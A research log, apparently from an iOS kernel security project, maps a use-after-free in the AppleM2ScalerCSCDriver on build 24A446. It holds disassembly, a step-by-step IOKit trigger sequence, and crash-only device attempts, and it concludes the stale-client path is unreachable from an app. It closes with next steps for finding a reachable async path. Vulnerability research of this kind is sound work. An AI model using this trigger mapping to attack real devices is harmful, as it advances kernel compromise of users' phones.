<!--
[INPUT]: depends on the extracted 24A446 and 24B119 AppleM2ScalerCSCDriver
        kexts, the installed SPBYHelper2 `probe`/`ioscall` commands, the
        MiPhone device session, and the XNU IOUserClient async-dispatch source.
[OUTPUT]: records the user-client path for the scaler UAF, the build-specific
          victim sequence with real addresses, the crash-only device attempt,
          and the reachability verdict for uid 501 on 24A446.
[POS]: device + static receipt for the public AppleM2ScalerCSCDriver UAF
       (CVE-2026-43655) against iOS 27.0.1. It separates "the service opens"
       from "the stale-op sequence is reachable".
-->

# AppleM2ScalerCSCDriver UAF — reachability and crash-only attempt on 24A446

Device: MiPhone, iPhone14,6 / A15 / t8110, iOS 27.0.1 build `24A446`, app uid 501.
Host work: 2026-11-25. No flash, restore, update, recovery, reboot, or helper
reinstall. No privilege-modification payload was sent; every device call below is
open/call/close only.

Kexts disassembled for this pass:

- A = `.analysis/27.2.1_24B156/kexts_a446/com.apple.driver.AppleM2ScalerCSCDriver`
- B = `.analysis/27.2.1_24B156/kexts_b119/com.apple.driver.AppleM2ScalerCSCDriver`

Both were disassembled by section (`__TEXT_EXEC` at `0x8cad710`), not `__TEXT`, so
the address-to-bytes mapping is the same one the runtime uses.

## 1. How the driver is reached from userland

| item | value |
|---|---|
| IOService / provider class | `AppleM2ScalerCSCDriver` (service name is the class name) |
| user client class | `IOSurfaceAcceleratorClient` (ctor `0x8d01960`, vtable `0x7e42810`) |
| matching dictionary | `IOServiceMatching("AppleM2ScalerCSCDriver")` |
| open | `IOServiceOpen(svc, mach_task_self(), type, &conn)`, type 0 |
| entitlement | none used; the helper's only entitlement is `com.apple.security.app-sandbox = false` |
| sandbox | uid 501 app process, no IOKit user-client entitlement |

Live receipt from this session (15:04 CST):

```text
probe — IOKit reachability from this container (task 0x203, open type 0, 0x0 = success)
  AppleM2ScalerCSCDriver   svc=0x43ab open=0x0(success) close=0x0
(read-only: matched services were only opened and closed)
```

The same path is recorded in the repo before this session:

- `results/miphone_device_recheck_2026-11-09.md` — `probe AppleM2ScalerCSCDriver`
  opened service `0x610b` at type 0 and closed it successfully, as uid 501; the
  same run recorded `sel 10 -> 0x00000000` and `sel 11 -> 0x00000000`.
- `results/scaler_teardown_delta_24A446_vs_24B119_2026-11-08.md` — the exact-size
  selector probe reached 10 and 11 and got `0xe00002f0` from selector 1.
- `results/wsB_memmap_inventory.md` §1/§1.4 — `IOSurfaceAcceleratorClient`
  "service opens" from an app container.

Dispatch is the legacy 0x30-byte `IOExternalMethod` table, returned by
`getTargetAndMethodForIndex` @ `0x8d01ffc` (re-disassembled here):

```text
0xfffffff008d01ffc: bti     c
0xfffffff008d02000: cmp     w2, #0xb
0xfffffff008d02004: b.hi    #0xfffffff008d02034
0xfffffff008d02008: mov     w8, #0x30
0xfffffff008d0200c: adrp    x9, #0xfffffff007e42000
0xfffffff008d02010: add     x9, x9, #0xe70
0xfffffff008d02014: umull   x8, w2, w8
0xfffffff008d02018: str     x0, [x1]
0xfffffff008d0201c: cmp     x8, w8, sxtw
0xfffffff008d02020: add     x0, x9, w8, sxtw
0xfffffff008d02034: mov     x0, #0
```

Table dump at `0xfffffff007e42e70` (12 entries × 0x30, handler at entry `+0x8`,
after chained-fixup decode):

```text
 0 flags=3 count1=0xffffffff count2=0         handler 0x8d0329c
 1 flags=3 count1=0x1b0        count2=0         handler 0x8d02b18
 2 flags=0 ..                                    handler 0x8d032ac
 3 flags=0 ..                                    handler 0x8d032bc
 4 flags=3 count1=0x20                           handler 0x8d03038
 5 flags=0 count2=1                              handler 0x8d02fd8
 6 flags=3 count1=0xfa8                          handler 0x8d03248
 7 flags=3 count1=8                              handler 0x8d0309c
 8 flags=3 count1=8                              handler 0x8d03340
 9 flags=3 count1=0x10                           handler 0x8d03420
10 flags=3 count1=0x18                           handler 0x8d035ec
11 flags=2 count2=0xffffffff                     handler 0x8d03690
```

**A plain uid-501 app with no IOKit entitlement can open this client.** That part
is proven, live, today, and repeatedly in the repo.

## 2. The victim sequence, mapped onto 24A446

### 2.1 Selector 10 — the marker/credit plant (`0x18` bytes)

`0x8d035ec`, re-disassembled:

```text
0xfffffff008d03604: cmp     x2, #0x18              ; structureInputSize must be exactly 0x18
0xfffffff008d03608: b.ne    #0xfffffff008d03640
0xfffffff008d03610: ldr     w8, [x1]               ; input[0..3] = property index
0xfffffff008d03614: cmp     w8, #4
0xfffffff008d03618: b.lo    #0xfffffff008d03668
0xfffffff008d03668: mov     w19, #0
0xfffffff008d0366c: str     w8, [x0, #0x160]       ; client+0x160 = index (<4)
0xfffffff008d03670: add     x8, x0, #0x168
0xfffffff008d03674: ldur    q0, [x20, #8]          ; input+8..0x17 (16 bytes)
0xfffffff008d03678: str     q0, [x8]               ; client+0x168..0x177 = value
```

So selector 10 is `{u32 index; u32 pad; u8 value[16]}` = 0x18 bytes, index must be
`< 4`, and it writes the caller-controlled marker to `client+0x160` plus a 16-byte
value to `client+0x168`. The constructor at `0x8d01be4` seeds that field to `2`
(`mov w9,#2; str w9,[x0,#0x160]`) with `0xc350` / `0x70000a120` at `+0x168`, so a
default client already carries a non-zero marker.

### 2.2 Selector 1 — the submission (`0x1b0` bytes)

Handler `0x8d02b18`:

```text
0xfffffff008d02b30: ldr     w8, [x0, #0x15c]       ; client mode flag
0xfffffff008d02b34: cbnz    w8, #0xfffffff008d02bc8
0xfffffff008d02b3c: cmp     x2, #0x1b0             ; structureInputSize must be exactly 0x1b0
0xfffffff008d02b40: b.ne    #0xfffffff008d02b94
0xfffffff008d02b4c: ldr     w1, [x0, #0x160]       ; <-- the selector-10 marker
0xfffffff008d02b50: mov     w0, #0xd0
0xfffffff008d02b54: movk    w0, #0x31b0, lsl #16
0xfffffff008d02b68: bl      #0xfffffff008dee928   ; cross-kext stub, marker in w1
0xfffffff008d02b90: b       #0xfffffff008d02514   ; submit
```

Common submit path `0x8d02514`:

```text
0xfffffff008d02538: ldr     x21, [x1, #8]          ; IOExternalMethodArguments.asyncWakePort
0xfffffff008d02568: cbz     x21, #0xfffffff008d02574
0xfffffff008d0256c: bl      #0xfffffff008d026a4   ; ASYNC branch
0xfffffff008d02574: bl      #0xfffffff008d0258c   ; SYNC branch
```

Async branch `0x8d026a4` (this is the only path that produces the stale op):

```text
0xfffffff008d02738: adrp    x0, #0xfffffff007e63000
0xfffffff008d0273c: add     x0, x0, #0xab0        ; op zone descriptor
0xfffffff008d02740: bl      #0xfffffff008dedfc8   ; alloc op
0xfffffff008d0275c: str     x19, [x20, #0x48]     ; op->client = client   (no retain)
0xfffffff008d0277c: str     x8,  [x20, #0x40]
0xfffffff008d02788: strb    w8,  [x20, #0x50]     ; op async flag (args bit 10)
0xfffffff008d0278c: ldr     x0, [x19, #0x138]     ; scheduler (pre-fix offset)
0xfffffff008d027a4: mov     x1, #0x8d02888        ; execute fn
0xfffffff008d027ac: mov     x4, x20               ; op
0xfffffff008d027b8: bl      #0xfffffff008db7950   ; enqueue + kick workloop
0xfffffff008d027d8: bl      #0xfffffff008d44eb0   ; build request; on failure -> cancel
0xfffffff008d027ec: bl      #0xfffffff008db7cd0   ; cancel (see 2.4)
```

The queued execute function `0x8d02888` is where the freed client is consumed:

```text
0xfffffff008d02888: ldrb    w8, [x1, #0x50]        ; op flag
0xfffffff008d028a8: ldr     x8, [x19, #0x48]      ; op->client
0xfffffff008d028ac: ldr     x8, [x8, #0x120]      ; client->provider
0xfffffff008d028e0: ldr     x20, [x19, #0x48]      ; op->client again
0xfffffff008d028f0: bl      #0xfffffff008dedf18   ; free op
0xfffffff008d028f4: ldr     x16, [x20]            ; *** client vtable from possibly freed object
0xfffffff008d02900: autda   x16, x17              ; diversifier = client address
0xfffffff008d02904: ldr     x8, [x16, #0x28]!
0xfffffff008d02934: braa    x16, x17              ; call client vtable+0x28
```

No retain is taken on the client when it is stamped into `op+0x48`, so client
teardown is the only lifetime control.

### 2.3 Teardown — the pre-fix shape on A

Client close `0x8d0203c` (re-disassembled; **no** store to `+0x138` anywhere in it):

```text
0xfffffff008d0203c: bti     c
0xfffffff008d02058: ldr     x0, [x0, #0x100]       ; provider
0xfffffff008d0209c: blraa   x8, x16               ; provider vtable+0x540(client)
0xfffffff008d020c8: ldr     x8, [x19, #0x138]     ; scheduler pointer, pre-fix offset
0xfffffff008d020e0: ldr     x0, [x19, #0x138]
0xfffffff008d020e4: bl      #0xfffffff008db8380   ; scheduler teardown / pending-list purge
0xfffffff008d02110: blraa   x8, x16               ; client vtable+0x2f0 (release), w1=0
```

B (24B119) close `0x8d38bc8`:

```text
0xfffffff008d38be4: mov     w8, #1
0xfffffff008d38be8: strb    w8, [x0, #0x138]       ; closed-state byte
0xfffffff008d38c5c: ldr     x8, [x19, #0x140]     ; scheduler relocated to +0x140
0xfffffff008d38c74: ldr     x0, [x19, #0x140]
0xfffffff008d38c78: bl      #0xfffffff008deefd0
```

B additionally contains 15 `ldrb`/`strb` accesses to `client+0x138` (e.g.
`0x8d38794 strb wzr`, `0x8d38be8 strb w8`, and loads at `0x8cff130`, `0x8d01a84`,
`0x8d27380`, `0x8d5445c`, `0x8d58508`, `0x8d58690`, `0x8d58e24`, `0x8d59008`,
`0x8d59490`, `0x8d82ebc`, `0x8d99de4`, `0x8dad198`). That is a post-close guard plus
a layout relocation on the newer build.

### 2.4 Why the queued entry can outlive the client

`0x8db7cd0` (cancel by request id) walks the pending list at `scheduler+0x2c30`:

```text
0xfffffff008db7cf8: ldr     x8, [x19, #0x2c30]
0xfffffff008db7d00: ldr     w9, [x8]               ; entry->id
0xfffffff008db7d04: cmp     w9, w20
0xfffffff008db7d18: ldrb    w9, [x8, #0x12]        ; cancellable bit
0xfffffff008db7d1c: tbz     w9, #0, #0xfffffff008db7d50
0xfffffff008db7d20: ...                            ; not cancellable -> return 0, entry stays
```

Enqueue (`0x8db78ac`) sets `entry+0x12` from whether the caller's status pointer was
NULL, and `0x8db7a70` kicks the workloop immediately (`scheduler vtable+0x20`).
The teardown `0x8db8380` only unlinks entries that are still on the pending list; it
cannot see an entry the worker has already dequeued. So the failure window is:
enqueue → worker dequeues → main thread's request-build fails → cancel can no longer
find the entry → `IOServiceClose` frees the client → worker calls
`client vtable+0x28` on freed memory (`0x8d028f4`).

### 2.5 Concrete argument sequence

```text
1. IOServiceMatching("AppleM2ScalerCSCDriver") -> IOServiceGetMatchingService
2. IOServiceOpen(svc, mach_task_self(), 0, &conn)                    // type 0
3. IOConnectCallStructMethod(conn, 10, in48, 0x18, NULL, NULL)
      in48 = { u32 index (0..3), u32 pad, u8 value[16] }             // client+0x160/0x168
4. IOConnectCallStructMethod(conn, 1, in, 0x1b0, NULL, NULL)
      in   = 0x1b0-byte transform; requires asyncWakePort != 0 to take 0x8d026a4
5. IOServiceClose(conn)                                              // frees the client
6. scheduler worker runs 0x8d02888 -> reads op+0x48 (freed client) -> client vtable+0x28
```

## 3. Crash-only device attempt

All calls were made through the installed helper, one command per invocation, from
the repo root. No payload modified privileges.

### 3.1 Selector 10 (marker plant) — live success

```text
ioscall 10 sync svc=AppleM2ScalerCSCDriver type=0 si=0 st=24 so=0 sto=0 w0=3 w1=0x4141414141414141
  IOServiceOpen kr=0x00000000 conn=0x103eb
  shape scalarIn=0 structIn=24 scalarOut=0 structOut=0
  SYNC  sel 10 -> 0x00000000
```

### 3.2 The async branch is refused by IOKit before the driver runs

```text
ioscall 1 async svc=AppleM2ScalerCSCDriver type=0 si=0 st=432 so=0 sto=0
  IOServiceOpen kr=0x00000000 conn=0x1003
  shape scalarIn=0 structIn=432 scalarOut=0 structOut=0
  ASYNC sel 1 -> 0xe00002c7          // kIOReturnUnsupported
```

`0xe00002c7` here is not the driver's: it is
`IOUserClient::externalMethod` (XNU `iokit/Kernel/IOUserClient.cpp:6717-6722`):

```c
if (args->asyncWakePort) {
    IOExternalAsyncMethod * method;
    object = NULL;
    if (!(method = getAsyncTargetAndMethodForIndex(&object, selector)) || !object) {
        return kIOReturnUnsupported;
    }
```

`IOUserClient::getAsyncTargetAndMethodForIndex` (`:2199`) forwards to
`getExternalAsyncMethodForIndex`, whose base implementation (`:2159-2162`) is
`return NULL;`. `IOSurfaceAcceleratorClient` does not override it. Verified from the
client's own vtable at `0x7e42810` (chained-fixup decoded):

```text
slot 172 -> 0xfffffff008d0203c   (client close / teardown)
slot 175 -> 0xfffffff008d02140
slot 178 -> 0xfffffff008d02198   (clientMemoryForType, dead 0xe00002bc stub)
slot 182 -> 0xfffffff008d01ffc   (getTargetAndMethodForIndex)
slot 183 -> 0xfffffff00a9c1400   (inherited kernel text: getAsyncTargetAndMethodForIndex)
kext-text slots in 0..199: [0, 1, 7, 14, 172, 175, 178, 182]
```

Slot 183 is next to `getTargetAndMethodForIndex` in `IOUserClient.h` (`:502-507`) and
points into kernel text, not AM2S text. So the async table is empty for this client
and the `asyncWakePort` branch at `0x8d026a4` is dead for app callers.

### 3.3 The reachable sibling path (sync) does enqueue, then fails — no stale op

```text
ioscall 1 sync svc=AppleM2ScalerCSCDriver type=0 si=0 st=432 so=0 sto=0
  IOServiceOpen kr=0x00000000 conn=0x4fbb
  shape scalarIn=0 structIn=432 scalarOut=0 structOut=0
  SYNC  sel 1 -> 0xe00002f0          // kIOReturnNotFound, from 0x8d44eb0 after enqueue
```

Size control (proves the handler body, not the table, produced the code):

```text
ioscall 1 sync svc=AppleM2ScalerCSCDriver type=0 si=0 st=24 so=0 sto=0
  IOServiceOpen kr=0x00000000 conn=0xbca3
  shape scalarIn=0 structIn=24 scalarOut=0 structOut=0
  SYNC  sel 1 -> 0xe00002c2          // BadArgument from the 0x1b0 gate at 0x8d02b3c
```

80 victim-shaped cycles (open → sel 1 with 0x1b0 → close), full log at
`results/scaler_uaf_2026-11-25/loop_sync_sel1.log`:

```text
iter 20:   IOServiceOpen kr=0x00000000 conn=0xc1e7   SYNC  sel 1 -> 0xe00002f0
iter 40:   IOServiceOpen kr=0x00000000 conn=0x51d7   SYNC  sel 1 -> 0xe00002f0
iter 60:   IOServiceOpen kr=0x00000000 conn=0xea63   SYNC  sel 1 -> 0xe00002f0
iter 80:   IOServiceOpen kr=0x00000000 conn=0xeacb   SYNC  sel 1 -> 0xe00002f0
done      160 lines
80          # count of 0xe00002f0
```

80/80 opened, submitted, and closed successfully; the transport never dropped. The
sync branch's queued entry carries the status stub `0x8d0287c` (`str w0,[x1]; ret`),
not `0x8d02888`, so even a won race on that branch never dereferences `op+0x48`.

### 3.4 Crash state after the run

```text
uid=501(mobile) euid=501(mobile) gid=501(mobile)
```

Crash pull into a fresh directory (`idevicecrashreport -u <udid> -k`) returned 274
files; the newest `panic-full-*` is `panic-full-2026-11-22-224339.0002.ips`, and no
`SPBYHelper*` or new `panic-full-*` report exists for 2026-11-25. The only
2026-11-25 reports are `LowBatteryLog-2026-11-25-122323.ips`,
`Analytics-2026-11-25-130710...session.ips.ca`,
`QuickLookUIExtension-2026-11-25-145053.ips` (another task's QuickLook run) and
`xp_amp_app_usage_dnu-2026-11-25-003934.ips`.

**No crash observed. No panic. No fresh report attributable to this run.**

## 4. Verdict

- **Service reachability: PROVEN.** `AppleM2ScalerCSCDriver` /
  `IOSurfaceAcceleratorClient` opens from a uid-501 app with no IOKit entitlement,
  live today (`svc=0x43ab open=0x0`).
- **Selector-1 handler and its scheduler enqueue: PROVEN.** The 0x1b0 gate returns
  `0xe00002c2` for a wrong size and `0xe00002f0` for the exact size, and `0xe00002f0`
  can only be produced after the enqueue at `0x8d027b8`/`0x8d0260c`.
- **The stale-client victim sequence: NOT REACHABLE on 24A446 from the app.** The
  only branch that stamps `op+0x48 = client` and later calls through it
  (`0x8d026a4` → `0x8d02888`) requires
  `IOExternalMethodArguments.asyncWakePort != 0`, and the IOKit layer refuses every
  wake-port call on this client (`kIOReturnUnsupported`) because
  `getAsyncTargetAndMethodForIndex` is the inherited kernel implementation (vtable
  slot 183 → `0xfffffff00a9c1400`). The reachable sync sibling enqueues a status-stub
  entry, so it cannot consume a freed client.
- **Not proven vulnerable, not proven fixed.** This result bounds the bug to the
  async transport; it does not show that 24A446 lacks the underlying lifetime defect
  (the missing closed-state store and `+0x138` scheduler offset are still present on
  A, and B still frees the client without a wait on in-flight work).
- **No privilege transition**: uid stayed 501 throughout.

### Next step

`T-SCALER-ASYNC-SURFACE`: find a caller of this scheduler that does supply an async
method table — i.e. an app-openable client whose `getExternalAsyncMethodForIndex`
is overridden, or the private `IOSurfaceAccelerator.framework` transport that queues
a transform and drops its client. Concretely: (1) enumerate every
`getExternalAsyncMethodForIndex` override in the 24A446 fileset and intersect with
app-openable classes whose `getTargetAndMethodForIndex` returns a table containing
the scaler's submit; (2) re-check the 26.4 `23E246` kext for an async override in
`IOSurfaceAcceleratorClient` — if 26.4 had one and 26.5 dropped it, that is the
public CVE's actual gate and would explain why 27.0.1 answers `0xe00002c7`; (3) only
after a callable async transport exists, re-run the crash-only sequence with the
selector-10 plant on the same connection (the device helper today cannot do
plant-then-async-submit in one connection: `ioscall` performs exactly one method per
open).
